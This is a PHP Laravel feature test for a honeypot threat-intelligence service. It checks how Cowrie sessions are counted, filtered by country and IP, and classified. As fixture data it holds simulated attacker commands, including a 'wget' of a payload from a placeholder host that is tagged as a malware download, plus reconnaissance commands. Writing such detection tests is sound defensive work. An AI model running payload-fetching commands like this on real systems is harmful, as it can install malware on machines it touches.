<?php

namespace Tests\Feature;

use App\Models\CowrieSession;
use App\Models\ThreatIp;
use App\Services\ThreatIntelService;
use Illuminate\Support\Facades\DB;
use Tests\TestCase;

class InterestingSessionsTest extends TestCase
{
    protected function setUp(): void
    {
        parent::setUp();

        foreach ([
            '2026_05_05_000001_create_threat_ips_table.php',
            '2026_05_06_000001_create_cowrie_sessions_table.php',
            '2026_05_06_000002_create_cowrie_logins_table.php',
            '2026_05_06_000003_create_cowrie_commands_table.php',
            '2026_05_09_230244_add_is_interesting_to_cowrie_sessions_table.php',
        ] as $migration) {
            (require database_path('migrations/'.$migration))->up();
        }

        config(['security.ignored_ips' => ['192.0.2.3']]);
    }

    public function test_count_uses_stored_classification_and_respects_country_and_ignored_ips(): void
    {
        $this->createSession('192.0.2.1', 'US', true);
        $this->createSession('192.0.2.2', 'LT', true);
        $this->createSession('192.0.2.3', 'US', true);
        $this->createSession('192.0.2.4', 'US', false);

        DB::enableQueryLog();
        $service = new ThreatIntelService;
        $this->assertSame(2, $service->getInterestingSessionsCount());
        $this->assertSame(1, $service->getInterestingSessionsCount('US'));
        $this->assertSame(0, $service->getInterestingSessionsCount('GB'));
        $this->assertStringNotContainsString('cowrie_commands', json_encode(DB::getQueryLog()));
    }

    public function test_list_limits_sessions_in_sql_and_preserves_command_classification(): void
    {
        $old = $this->createSession('192.0.2.1', 'US', true, '2026-01-01 01:00:00');
        $new = $this->createSession('192.0.2.2', 'US', true, '2026-01-01 02:00:00');
        $this->createSession('192.0.2.3', 'US', true, '2026-01-01 03:00:00');
        $this->createSession('192.0.2.4', 'LT', true, '2026-01-01 04:00:00');
        $this->createSession('192.0.2.5', 'US', false, '2026-01-01 05:00:00');
        $new->commands()->create(['input' => 'wget http://example.test/payload', 'timestamp' => now()]);
        $new->commands()->create(['input' => 'uname -a', 'timestamp' => now()]);
        $old->commands()->create(['input' => 'whoami', 'timestamp' => now()]);

        $results = (new ThreatIntelService)->getInterestingSessions(limit: 1, countryCode: 'US');

        $this->assertCount(1, $results);
        $this->assertSame($new->session, $results[0]['session']);
        $this->assertContains('malware download', $results[0]['tags']);
        $this->assertSame(['threat', 'fingerprint'], array_column($results[0]['commands'], 'class'));
        $this->assertSame([], (new ThreatIntelService)->getInterestingSessions(countryCode: 'GB'));
    }

    private function createSession(string $ip, string $country, bool $interesting, string $started = '2026-01-01 00:00:00'): CowrieSession
    {
        $source = ThreatIp::create(['ip' => $ip, 'country_code' => $country]);

        return CowrieSession::create([
            'ip_id' => $source->id,
            'session' => md5($ip),
            'started_at' => $started,
            'is_interesting' => $interesting,
        ]);
    }
}
